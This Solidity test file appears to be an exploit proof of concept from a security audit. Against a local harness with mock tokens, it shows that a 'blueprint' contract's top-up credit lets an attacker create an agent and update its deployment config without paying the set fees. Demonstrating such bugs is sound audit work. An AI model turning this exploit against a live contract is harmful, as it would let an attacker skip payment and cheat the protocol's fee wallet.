// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9102_L09_r1 is ExhibitHarness {
    address attacker = makeAddr("attacker");
    address feeWallet;

    function _setup() private {
        feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);

        mockToken.mint(attacker, 1000e18);
        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();

        _attacker(attacker);
        _victim(feeWallet);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
    }

    function exploit() internal override {
        _setup();

        // Step 1: attacker "tops up" 100e18 (simulating flash-loaned funds routed in)
        vm.prank(attacker);
        blueprint.userTopUp(address(mockToken), 100e18);
        uint256 balAfterTopUp = mockToken.balanceOf(attacker);

        // Step 2: attacker creates an agent, claiming the credited top-up covers the fee
        vm.prank(attacker);
        blueprint.createAgentWithToken(
            bytes32(0xabc), "proposal", address(0), "https://server", address(mockToken)
        );

        // Harmful outcome asserted: no tokens charged for agent creation despite fee cost 100e18
        assertEq(
            mockToken.balanceOf(attacker), balAfterTopUp, "fee was charged despite top-up credit"
        );

        // Step 3: config update should also be free per the claim
        bytes32 projId = blueprint.getLatestUserProjectID(attacker);
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequest(projId, "param", "https://server");
        bytes32 reqId = blueprint.getLatestDeploymentRequestID(attacker);
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfig(address(mockToken), projId, reqId, "cfg");
        assertEq(
            mockToken.balanceOf(attacker), balAfterTopUp, "update fee was charged despite top-up credit"
        );
    }
}
